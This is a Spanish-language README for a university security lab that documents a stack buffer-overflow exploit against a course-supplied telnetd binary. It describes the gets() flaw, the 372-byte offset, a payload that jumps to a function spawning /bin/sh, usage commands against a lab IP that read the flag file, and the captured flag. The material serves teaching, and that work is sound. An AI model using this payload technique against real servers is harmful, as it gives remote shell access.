# Parte 2 — Exploit contra el binario del profesorado

Exploit de Buffer Overflow contra `telnet.4/telnetd4.32.bin`, el binario
proporcionado por el profesorado (ELF 32 bits, Intel 80386, estaticamente
enlazado, no stripped). El objetivo es llegar a la funcion `execute_cmd`.

## Analisis realizado

- **Arquitectura:** `file telnet.4/telnetd4.32.bin` → ELF 32-bit LSB,
  Intel 80386, estaticamente enlazado, no stripped.
- **Protecciones (`checksec`):** RELRO parcial, canario de pila presente
  a nivel de binario, NX activado, sin PIE (base fija `0x8048000`).
- **Funcion vulnerable:** `verifyUserPass` (`0x08049995`). Lee la
  contrasena con `gets()` sobre un buffer de pila en `ebp-0x170`, sin
  ninguna comprobacion de tamano.
- **Canario:** aunque `checksec` detecta canario en el binario, se
  comprobo con `objdump -d --disassemble=verifyUserPass` que esa
  funcion en concreto **no** usa `%gs:0x14`. El canario solo protege
  funciones internas de glibc (`dlerror_run`, `pthread_cond_timedwait`,
  etc.), no el codigo del reto. Por eso el BOF llega directo al EIP
  guardado sin tener que tratar ningun canario.
- **Offset hasta la direccion de retorno:** **372 bytes**. Medido con
  gdb + patron ciclico de pwntools (`cyclic(600)` como contrasena,
  crash con `EIP = 0x64616173`, `cyclic_find(0x64616173) -> 372`).
  Verificado despues ejecutando el binario real con
  `payload = b"A"*372 + p32(0x0804a052)` bajo gdb con breakpoint en
  `execute_cmd`: el breakpoint se dispara correctamente.
- **Objetivo del salto:** `execute_cmd` (`0x0804a052`) llama
  directamente a `system("/bin/sh ")`, dando una shell que hereda el
  stdin/stdout de la conexion TCP.

## Requisitos

```sh
pip install pwntools
```

## Uso

```sh
python3 exploit.py <IP> <PUERTO>
```

Ejemplo contra el binario del profesorado:

```sh
python3 exploit.py 10.6.31.40 4218
```

Por defecto abre una shell interactiva. Para ejecutar comandos puntuales
sin entrar en modo interactivo:

```sh
python3 exploit.py 10.6.31.40 4218 --cmd whoami --cmd id --cmd "cat /flags/ssi18_flag.txt"
```

`--offset` y `--addr` permiten sobreescribir el offset (372 por defecto)
y la direccion de `execute_cmd` (`0x0804a052` por defecto) si se usa
contra otra copia del binario donde estos valores difieran; no deben
asumirse sin volver a medirlos con gdb.

## Prueba local

Para probar contra una copia local del binario (requiere colocar un
`etc/passwd` junto al ejecutable, con el mismo formato que
`telnet.4/etc/passwd.txt`, porque el binario abre literalmente
`./etc/passwd`):

```sh
cd telnet.4
ln -s passwd.txt etc/passwd   # solo si no existe ya
socat TCP-LISTEN:4218,reuseaddr,fork EXEC:./telnetd4.32.bin &
python3 "../Trabajo Final SSI Parte 2/exploit.py" 127.0.0.1 4218
```

## Flag

La flag remota se encontro en `/flags/<usuario>_flag.txt` (no en
`/flag/flag.txt`), legible solo por el usuario que ejecuta el binario
(en este caso `ssi18`, permisos `640`). Obtenida y verificada:

```
trabajo{db572e8a51665e4a3b4e7b0f06517320}
```
